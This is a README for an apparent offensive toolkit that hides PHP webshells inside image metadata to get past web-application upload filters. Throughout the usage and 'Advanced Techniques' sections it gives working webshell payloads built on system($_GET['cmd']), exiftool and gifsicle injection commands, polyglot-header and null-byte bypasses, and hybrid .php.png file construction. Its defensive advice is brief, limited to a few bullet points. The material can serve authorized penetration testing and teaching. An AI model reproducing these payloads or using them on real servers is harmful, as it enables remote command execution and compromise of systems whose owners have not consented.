# Image Metadata Shell Injector Lab

![License](https://img.shields.io/badge/License-MIT-green.svg)
![Version](https://img.shields.io/badge/Version-1.0.0-blue.svg)
![Purpose](https://img.shields.io/badge/Purpose-Security%20Research%20%7C%20Penetration%20Testing-red.svg)
![Language](https://img.shields.io/badge/Language-Bash%20%7C%20Python-yellow.svg)

> **⚠️ IMPORTANT LEGAL NOTICE**  
> Legal Disclaimer: This project is for authorized security research and ethical hacking only. Use these tools on systems you own or have explicit written permission for. The authors are not responsible for any misuse or damage caused by this software.

## Overview

The Image Metadata Shell Injector Lab is a comprehensive toolkit designed for security researchers and penetration testers to demonstrate and assess file upload vulnerabilities in web applications. This suite embeds PHP webshells into image metadata fields, supporting JPEG, PNG, and GIF formats with interactive metadata tag selection capabilities.

**Key Features:**
- Multi-format image support (JPEG, PNG, GIF)
- Interactive metadata tag selection
- Non-destructive processing (preserves original files)
- Cross-platform compatibility (Bash and Python implementations)
- Educational webshell examples included

---

## Table of Contents

- [Prerequisites](#prerequisites)
- [Installation](#installation)
- [Tool Documentation](#tool-documentation)
  - [embed_webshell.sh](#embed_webshellsh)
  - [embed_webshell.py](#embed_webshellpy)
  - [webshell_examples](#webshell_examples)
- [Supported Formats and Metadata Tags](#supported-formats-and-metadata-tags)
- [Usage Examples](#usage-examples)
- [Advanced Techniques](#advanced-techniques)
- [Project Structure](#project-structure)
- [Security Considerations](#security-considerations)
- [Contributing](#contributing)
- [Changelog](#changelog)
- [License](#license)
- [References and Resources](#references-and-resources)

---

## Prerequisites

Before using this toolkit, ensure the following dependencies are installed on your system:

### Required Tools
- **ExifTool**: Metadata manipulation utility
  ```bash
  # Ubuntu/Debian
  sudo apt-get install libimage-exiftool-perl
  
  # macOS
  brew install exiftool
  
  # CentOS/RHEL
  sudo yum install perl-Image-ExifTool
  ```

- **Python 3.6+**: For the Python implementation
- **Bash 4.0+**: For shell script execution

### Optional Tools
- **Gifsicle**: Enhanced GIF manipulation
  ```bash
  # Ubuntu/Debian
  sudo apt-get install gifsicle
  
  # macOS
  brew install gifsicle
  ```

---

## Installation

1. **Clone the repository:**
   ```bash
   git clone https://github.com/yourusername/image-metadata-shell-injector-lab.git
   cd image-metadata-shell-injector-lab
   ```

2. **Set executable permissions:**
   ```bash
   chmod +x embed_webshell.sh
   ```

3. **Verify installation:**
   ```bash
   ./embed_webshell.sh --help
   python3 embed_webshell.py --help
   ```

---

## Tool Documentation

### embed_webshell.sh

**Bash Implementation**

A robust shell script providing comprehensive image metadata manipulation capabilities.

**Features:**
- Automatic image type detection (GIF, PNG, JPEG)
- Dynamic metadata tag discovery
- Interactive tag selection interface
- Comprehensive error handling
- Original file preservation

**Usage:**
```bash
./embed_webshell.sh <input_image> <webshell_payload>
```

**Example:**
```bash
./embed_webshell.sh sample.jpg webshell_examples/webshell.php
```

### embed_webshell.py

**Python Implementation**

A Python-based alternative offering enhanced cross-platform compatibility.

**Features:**
- Cross-platform compatibility
- Advanced metadata filtering
- Pre-embedding metadata inspection
- Interactive tag selection
- Comprehensive logging capabilities

**Usage:**
```bash
python3 embed_webshell.py <input_image> <webshell_payload>
```

**Example:**
```bash
python3 embed_webshell.py sample.png webshell_examples/webshell.php
```

### webshell_examples

**Sample Payload Directory**

Contains educational webshell examples designed for controlled testing environments.

**Included Files:**
- `webshell.php`: Basic command execution webshell with bypass techniques

**Sample Payload Structure:**
```php
%PDF-1.4 GIF89a;<?php echo "<pre>";system($_GET['cmd']); ?>
```

---

## Supported Formats and Metadata Tags

| Image Format | Supported Metadata Tags |
|--------------|-------------------------|
| **JPEG/JPG** | Comment, Description, Title, Artist, Software, Copyright, UserComment |
| **PNG**      | Comment, Description, Title, Author, Software, Creation Time |
| **GIF**      | Comment, Description, Author, Software |

**Note:** Only writable metadata tags are displayed during interactive selection. Some tags may have format-specific limitations.

---

## Usage Examples

### Basic Workflow

1. **Prepare your payload:**
   ```bash
   # Use provided example
   cp webshell_examples/webshell.php my_payload.php
   
   # Or create custom payload
   echo '<?php system($_GET["cmd"]); ?>' > custom_payload.php
   ```

2. **Execute embedding:**
   ```bash
   # Using Bash script
   ./embed_webshell.sh target_image.jpg my_payload.php
   
   # Using Python script
   python3 embed_webshell.py target_image.jpg my_payload.php
   ```

3. **Select metadata field** from the interactive menu

4. **Verify embedding:**
   ```bash
   # Inspect metadata
   exiftool -Comment target_image_Comment.jpg
   
   # View all metadata
   exiftool target_image_Comment.jpg
   ```

### Advanced Usage

**Batch Processing:**
```bash
# Process multiple images
for img in *.jpg; do
    ./embed_webshell.sh "$img" webshell_examples/webshell.php
done
```

**Custom Output Naming:**
```bash
# Specify custom output names
./embed_webshell.sh input.png payload.php
# Outputs: input_Comment.png, input_Description.png, etc.
```

---

## Advanced Techniques

### Manual Metadata Injection

For advanced users requiring direct control over the embedding process:

```bash
# Direct ExifTool usage
exiftool -Comment='<?php system($_GET["cmd"]); ?>' input.jpg -o output.jpg

# GIF-specific injection using Gifsicle
gifsicle < input.gif --comment="$(cat payload.php)" > output.php.gif

# Binary concatenation method
cat input.png payload.php > hybrid.php.png
cat input.jpg payload.php > hybrid.php.jpg
cat input.gif payload.php > hybrid.php.gif
```

### Bypass Techniques

**Multi-format headers:**
```php
%PDF-1.4 GIF89a;<?php echo "<pre>";system($_GET['cmd']); ?>
```

**Null byte injection (legacy systems):**
```php
<?php system($_GET['cmd']); ?>\x00.jpg
```

---

## Project Structure

```
Image-Metadata-Shell-Injector-Lab/
├── embed_webshell.sh          # Primary Bash implementation
├── embed_webshell.py          # Python alternative
├── webshell_examples/         # Educational payload examples
│   └── webshell.php          # Basic webshell sample
├── tests/                     # Test images and cases
│   ├── sample.jpg
│   ├── sample.png
│   └── sample.gif
├── docs/                      # Additional documentation
│   └── USAGE_GUIDE.md
├── LICENSE                    # MIT License
├── README.md                  # This file
└── .gitignore                # Git ignore rules
```

---

## Security Considerations

### Defensive Measures

When testing web applications, consider these common defensive implementations:

- **File type validation** based on magic bytes
- **Metadata stripping** during upload processing
- **Content Security Policy (CSP)** headers
- **File execution prevention** in upload directories
- **Sandboxed file processing**

### Responsible Disclosure

If vulnerabilities are discovered during testing:

1. Document findings thoroughly
2. Follow responsible disclosure practices
3. Provide clear remediation guidance
4. Allow reasonable time for fixes before public disclosure

---

## Contributing

We welcome contributions from the security research community!

### How to Contribute

1. **Fork the repository**
2. **Create a feature branch:** `git checkout -b feature/enhancement`
3. **Commit changes:** `git commit -am 'Add new feature'`
4. **Push to branch:** `git push origin feature/enhancement`
5. **Submit a Pull Request**

### Contribution Guidelines

- Follow existing code style and formatting
- Include comprehensive documentation for new features
- Add test cases where applicable
- Ensure all tools maintain cross-platform compatibility
- Update README.md for significant changes

### Bug Reports

Please report bugs via GitHub Issues with:
- Detailed description of the issue
- Steps to reproduce
- Expected vs. actual behavior
- System information (OS, tool versions)

---

## Changelog

### Version 1.0.0 (Current)
- Initial release
- Bash and Python implementations
- Support for JPEG, PNG, GIF formats
- Interactive metadata tag selection
- Educational webshell examples
- Comprehensive documentation

---

## License

This project is licensed under the **MIT License**. See the [LICENSE](./LICENSE) file for complete terms.

```
MIT License

Copyright (c) 2025 Bugm1ner

Permission is hereby granted, free of charge, to any person obtaining a copy
of this software and associated documentation files (the "Software"), to deal
in the Software without restriction, including without limitation the rights
to use, copy, modify, merge, publish, distribute, sublicense, and/or sell
copies of the Software, and to permit persons to whom the Software is
furnished to do so, subject to the following conditions:

The above copyright notice and this permission notice shall be included in all
copies or substantial portions of the Software.

THE SOFTWARE IS PROVIDED "AS IS", WITHOUT WARRANTY OF ANY KIND, EXPRESS OR
IMPLIED, INCLUDING BUT NOT LIMITED TO THE WARRANTIES OF MERCHANTABILITY,
FITNESS FOR A PARTICULAR PURPOSE AND NONINFRINGEMENT. IN NO EVENT SHALL THE
AUTHORS OR COPYRIGHT HOLDERS BE LIABLE FOR ANY CLAIM, DAMAGES OR OTHER
LIABILITY, WHETHER IN AN ACTION OF CONTRACT, TORT OR OTHERWISE, ARISING FROM,
OUT OF OR IN CONNECTION WITH THE SOFTWARE OR THE USE OR OTHER DEALINGS IN THE
SOFTWARE.
```

**⚠️ Unauthorized use on systems without explicit permission is strictly prohibited and may be illegal.**

---

## References and Resources

### Documentation
- [ExifTool Official Documentation](https://exiftool.org/)
- [Gifsicle Manual](http://www.lcdf.org/gifsicle/man.html)
- [OWASP File Upload Security](https://owasp.org/www-community/vulnerabilities/Unrestricted_File_Upload)

### Security Research
- [OWASP Web Security Testing Guide](https://owasp.org/www-project-web-security-testing-guide/)
- [SANS Penetration Testing Resources](https://www.sans.org/white-papers/)
- [CVE Database](https://cve.mitre.org/)

### Legal and Ethical Guidelines
- [NIST Cybersecurity Framework](https://www.nist.gov/cyberframework)
- [Responsible Disclosure Guidelines](https://www.bugcrowd.com/resource/what-is-responsible-disclosure/)

---

**Made with ❤️ for the security research community**